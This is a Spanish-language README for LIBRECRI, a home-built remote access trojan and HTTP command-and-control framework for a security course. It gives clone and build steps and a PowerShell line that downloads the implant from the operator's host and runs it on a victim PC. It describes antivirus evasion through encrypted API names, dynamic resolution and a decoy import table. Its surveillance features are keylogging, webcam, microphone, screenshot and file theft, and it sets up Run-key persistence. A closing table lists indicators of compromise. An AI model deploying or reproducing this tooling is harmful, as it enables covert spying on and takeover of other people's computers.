# LIBRECRI: Custom HTTP C2 Framework

Framework ofensivo educativo que implementa un troyano de acceso remoto (RAT) desde cero.
Desarrollado para el curso de **Seguridad de Aplicaciones, IDEX Carlos Salazar Romero**.

## ¿Qué es LIBRECRI?

LIBRECRI (Libre C Remote Implant) es un sistema de comando y control (C2) que permite controlar una computadora Windows de forma remota desde Kali Linux. Se comunica usando el protocolo HTTP, el mismo de las páginas web, con mensajes cifrados.

El proyecto tiene tres partes:

| Archivo | Qué hace |
|---|---|
| `generador.py` | Script principal. Genera el implant y el servidor automáticamente. |
| `implant.exe` | Se ejecuta en la PC víctima. Se conecta en silencio al C2. |
| `c2_server.py` | Corre en Kali. Recibe la conexión y nos da una consola de control. |

> **Uso exclusivamente académico y en entornos de laboratorio controlados.**

## Dependencias y por qué se necesitan

### Python 3

El generador (`generador.py`) y el servidor C2 (`c2_server.py`) están escritos en Python.
Python se usa porque:

- Tiene un servidor HTTP integrado (`http.server`), no se necesita instalar librerías externas.
- Permite generar código C dinámicamente como texto e insertar las claves de cifrado en cada compilación.
- Es fácil de leer, modificar y extender.

### mingw-w64

Es un compilador cruzado: permite compilar código C para Windows desde Linux.
Se necesita porque:

- El implant está escrito en C puro y tiene que ser un `.exe` nativo de Windows.
- No queremos compilarlo en Windows, lo cual requeriría Visual Studio instalado ahí.
- Desde Kali, `x86_64-w64-mingw32-gcc` produce ejecutables `.exe` de 64 bits sin necesitar Windows.

```bash
# Instalar ambas dependencias de una vez
sudo apt update && sudo apt install mingw-w64 python3 -y
```

## Uso desde cero

```bash
# 1. Instalar dependencias (solo una vez)
sudo apt update && sudo apt install mingw-w64 python3 -y

# 2. Clonar el repo
git clone https://github.com/davestinhast/LIBRECRI
cd LIBRECRI

# 3. Correr el generador
#    Pide: IP de Kali, puerto, nombre del exe
#    Produce: implant.exe + c2_server.py + sirve el exe en :8080
python3 generador.py

# 4. En otra terminal: levantar el servidor C2
python3 c2_server.py

# Si da "Address already in use" al reiniciar:
pkill -f c2_server.py && python3 c2_server.py
```

En la PC víctima (Windows), descargar y ejecutar el implant:

```powershell
# Reemplazar IP y nombre según lo que pidió el generador
Invoke-WebRequest -Uri "http://<IP_KALI>:8080/implant.exe" -OutFile "$env:TEMP\implant.exe"
Start-Process "$env:TEMP\implant.exe"
```

## Arquitectura

```
┌──────────────────────────────────────────────────────────┐
│                        KALI LINUX                        │
│                                                          │
│   generador.py                                           │
│       │                                                  │
│       ├── genera claves únicas (FNK 1 byte, PK 16 bytes) │
│       ├── escribe código C del implant con esas claves   │
│       ├── compila con mingw-w64 -> implant.exe           │
│       ├── genera c2_server.py con las mismas claves      │
│       └── sirve el .exe por HTTP en :8080                │
│                                                          │
│   c2_server.py <---- HTTP polling ----> implant.exe      │
│       (consola del operador)              (PC víctima)   │
└──────────────────────────────────────────────────────────┘
```

Flujo de comunicación:

1. El implant despierta cada **850 ms** y pregunta al servidor: `GET /cmd`
2. Si hay una orden, el servidor responde con el comando cifrado.
3. El implant descifra la orden, la ejecuta y captura la salida.
4. El implant manda el resultado cifrado de vuelta: `POST /res`
5. El servidor descifra y muestra el resultado en pantalla.

## Técnicas implementadas

### Cifrado XOR por compilación

Dos capas de XOR generadas aleatoriamente en cada build:

- **FNK (1 byte):** cifra los nombres de funciones API dentro del binario. `CreateThread`, `WSASocket`, etc. no aparecen como texto en el ejecutable, van mezclados con la clave.
- **PK (16 bytes):** cifra el tráfico HTTP entre implant y servidor. Sin la clave correcta, el tráfico no es legible.

Cada compilación produce claves distintas, lo que genera bytes distintos en el ejecutable y elimina cualquier firma estática común entre builds.

### Resolución dinámica de API (IAT camouflage)

Los antivirus revisan qué funciones importa un ejecutable (Import Address Table). Si ven `CreateRemoteThread` o `WSASocket`, levantan alertas.

LIBRECRI **no importa ninguna función sospechosa en el IAT**. Las carga en tiempo de ejecución usando `GetProcAddress` con los nombres descifrados dinámicamente:

```c
// Los nombres de funciones van cifrados en el binario
// Se descifran en el stack justo antes de usarlos
char fn[32];
_xs(fn, _k_CreateThread, 12);        // descifra "CreateThread"
gCTH = GetProcAddress(hKernel, fn);  // guarda el puntero
```

DLLs resueltas dinámicamente (no visibles en el IAT):

| DLL | Funciones | Cantidad |
|---|---|---|
| `kernel32.dll` | CreateProcessA, CreatePipe, ReadFile, Sleep, CreateThread... | 11 |
| `ws2_32.dll` | WSAStartup, WSASocketA, connect, send, recv... | 9 |
| `advapi32.dll` | GetUserNameA, RegOpenKeyExA, RegQueryValueExA... | 4 |
| `user32.dll` | SetWindowsHookExA, CallNextHookEx, GetMessageA... | 4 |

### Decoy IAT

Para que el IAT no aparezca vacío (lo cual también es sospechoso), el implant importa funciones inocuas de 5 DLLs que no levantan alarmas:

| DLL | Funciones (decoy) |
|---|---|
| `comctl32.dll` | `InitCommonControlsEx`, `ImageList_Create` |
| `crypt32.dll` | `CertOpenSystemStoreA`, `CertCloseStore` |
| `version.dll` | `GetFileVersionInfoSizeA`, `GetFileVersionInfoA` |
| `winmm.dll` | `waveOutGetNumDevs`, `waveOutGetVolume` |
| `imm32.dll` | `ImmGetDefaultIMEWnd`, `ImmIsIME` |

### Keylogger con WH_KEYBOARD_LL

Windows tiene un sistema de hooks que permite a un programa recibir notificaciones de cada tecla presionada en todo el sistema. El hook tipo `WH_KEYBOARD_LL` (tipo 13) es de bajo nivel y captura las teclas antes de que lleguen a cualquier aplicación.

```c
// Se instala con SetWindowsHookExA y un message loop en hilo separado
// Cada pulsación llega a _kbhook(), se mapea a texto legible
// y se acumula en un buffer de 32 KB en memoria
```

Comandos: `keyscan_start` / `keyscan_dump` / `keyscan_stop`

### Captura de pantalla

PowerShell usa `System.Drawing` (librería de Windows, ya instalada) para copiar el contenido de la pantalla a un Bitmap, lo serializa como PNG y lo retorna en Base64. El servidor limpia el Base64, corrige el padding y guarda el PNG en el escritorio.

Buffer máximo de salida: **4 MB**. Una captura de pantalla 1080p puede superar 1 MB en Base64.

### Cámara web (avicap32)

Script C# compilado en tiempo real por PowerShell (`Add-Type`). Usa `avicap32.dll`, la API de Windows para cámaras vía DirectShow:

1. `capCreateCaptureWindowA` crea una ventana de captura invisible
2. `WM_CAP_DRIVER_CONNECT` conecta la primera cámara disponible
3. Espera 1.5s para que la cámara se estabilice
4. `WM_CAP_GRAB_FRAME` captura un frame
5. `WM_CAP_FILE_SAVEDIB` guarda como BMP en `%TEMP%`

### Grabación de micrófono (waveIn API)

Script C# compilado en tiempo real. Usa `winmm.dll`, la API de audio de Windows:

1. `waveInOpen` abre el dispositivo de audio (PCM 16kHz, mono, 16 bits)
2. Asigna buffer de `N_segundos x 32000 bytes`
3. `waveInStart` + `Thread.Sleep(N * 1000)` graba durante N segundos
4. Construye manualmente el encabezado WAV RIFF y retorna el archivo en Base64

Buffer de recepción del implant: **24 KB**. El comando del micrófono con el C# codificado en Base64 UTF-16LE supera 6,000 bytes.

### Persistencia de sesión y navegación de directorios

El servidor mantiene el directorio de trabajo actual del implant en una variable `_CWD`. Cada comando de shell lleva el prefijo `cd /d "<CWD>" &&` antes de ejecutarse, permitiendo que `cd` funcione de forma persistente entre comandos. Sin este truco, el implant siempre volvería al directorio inicial porque lanza un proceso `cmd.exe` nuevo por cada orden.

## Cómo se construyó

### 1. Canal de comunicación HTTP

Lo primero fue diseñar el protocolo. Se eligió HTTP porque atraviesa casi cualquier firewall sin requerir reglas especiales. El implant hace polling activo (pregunta cada 850ms) en vez de esperar que el servidor lo llame, lo que evita que el servidor necesite alcanzar directamente la red de la víctima.

### 2. El generador

Se escribió un script Python que construye el código fuente C como strings, insertando las claves y parámetros de red antes de compilar. El resultado es un par implant+servidor con claves únicas e indisolublemente ligadas: un servidor generado con claves distintas rechaza silenciosamente al implant incorrecto.

### 3. El implant en C

Se eligió C porque produce ejecutables nativos pequeños sin dependencias de runtime externas. Se usó `mingw-w64` como compilador cruzado desde Kali. El implant usa `__attribute__((constructor))` para inicializarse antes de `WinMain`, verifica un mutex global `Global\LCRI_INST` para evitar múltiples instancias y lanza el hilo C2 en background.

### 4. Resolución dinámica y ofuscación

Se estudió la estructura del IAT de los ejecutables PE de Windows y se aplicó la técnica de cargar funciones con `GetProcAddress` en tiempo de ejecución, con los nombres cifrados con XOR. Los decoys en el IAT visible se agregaron para que el análisis automático no detecte un IAT inusualmente vacío.

### 5. Módulos de captura

- **Screenshot:** PowerShell one-liner con `System.Drawing`.
- **Webcam y micrófono:** C# inline compilado en tiempo real con `Add-Type`. El C# se pasa al implant como un PowerShell EncodedCommand (Base64 UTF-16LE) para evitar problemas de escape en la línea de comandos.
- **Keylogger:** C nativo con `SetWindowsHookExA` en hilo separado con message loop.

### 6. Errores encontrados y cómo se resolvieron

| Problema | Causa raíz | Solución |
|---|---|---|
| Screenshot "incorrect padding" | PowerShell mete saltos de línea en el Base64 | Strip de whitespace antes de decodificar |
| Screenshot corrupto / "unexpected end of file" | MAXOUT=128KB truncaba la imagen de ~1MB | MAXOUT subido a 4 MB |
| `record_mic` retornaba inmediatamente sin grabar | Comando de 6272 bytes mayor a CBUF de 4096 bytes | CBUF subido a 24 KB |
| `cd` no persistía entre comandos | Cada orden lanza un `cmd.exe` nuevo desde el CWD original | Variable `_CWD` en el servidor con prefijo `cd /d` |
| "Address already in use" al reiniciar el servidor | Socket en estado TIME_WAIT | `SO_REUSEADDR` con `allow_reuse_address = True` |

## Comandos disponibles

| Comando | Descripción | Resultado |
|---|---|---|
| `sysinfo` | Info del sistema: hostname, OS, usuario | Pantalla |
| `getuid` | Usuario y dominio actuales | Pantalla |
| `screenshot` | Foto del escritorio completo | .png en ~/Desktop |
| `webcam_snap` | Foto con la cámara web | .bmp en ~/Desktop |
| `keyscan_start` | Activa el registro de teclas | ninguno |
| `keyscan_dump` | Muestra las teclas capturadas | Pantalla |
| `keyscan_stop` | Desactiva el registro | ninguno |
| `record_mic -d N` | Graba N segundos de micrófono | .wav en ~/Desktop |
| `download <ruta>` | Descarga un archivo de la víctima | Archivo en ~/Desktop |
| `cd <ruta>` | Cambia directorio (persiste) | Pantalla |
| `ls` | Lista archivos | Pantalla |
| `cat <archivo>` | Muestra contenido de archivo | Pantalla |
| `ps` | Procesos activos | Pantalla |
| `clipboard` | Contenido del portapapeles | Pantalla |
| `persist <nombre>` | Persistencia en inicio de Windows | ninguno |
| `net` | Configuración de red | Pantalla |
| `close` | Cierra sesión, espera nueva conexión | ninguno |
| `exit` | Apaga implant y servidor | ninguno |
| `<cualquier texto>` | Se ejecuta en cmd.exe de la víctima | Pantalla |

## Comparación con Meterpreter

| Característica | LIBRECRI | Meterpreter sin ofuscar |
|---|---|---|
| Transporte | HTTP/1.0 polling | TCP raw / HTTPS |
| Cifrado | XOR 16 bytes | AES-256 + RSA |
| Ejecución | .exe en disco | Reflective DLL injection, solo RAM |
| Firmas AV conocidas | Ninguna, build único | Muy detectado |
| Extensiones | Comandos fijos | Módulos dinámicos cargables |
| Múltiples sesiones | No | Sí |
| Post-explotación avanzada | No | getsystem, hashdump, pivoting |

LIBRECRI supera a Meterpreter sin ofuscar en evasión estática por no tener firmas conocidas. Meterpreter con ofuscadores y reflective injection supera a LIBRECRI en todo lo demás.

## Indicadores de compromiso (IOC)

| Categoría | Indicador |
|---|---|
| Red | GET /cmd y POST /res cada ~850ms |
| Red | Cabecera X-MID: hostname en peticiones HTTP |
| Proceso | Ejecutable GUI sin ventana visible haciendo conexiones de red |
| IAT | Solo imports de comctl32, crypt32, version, winmm, imm32 |
| Keylogger | SetWindowsHookExA con WH_KEYBOARD_LL desde proceso sin ventana |
| Persistencia | HKCU\Software\Microsoft\Windows\CurrentVersion\Run\nombre |
| Mutex | Global\LCRI_INST |
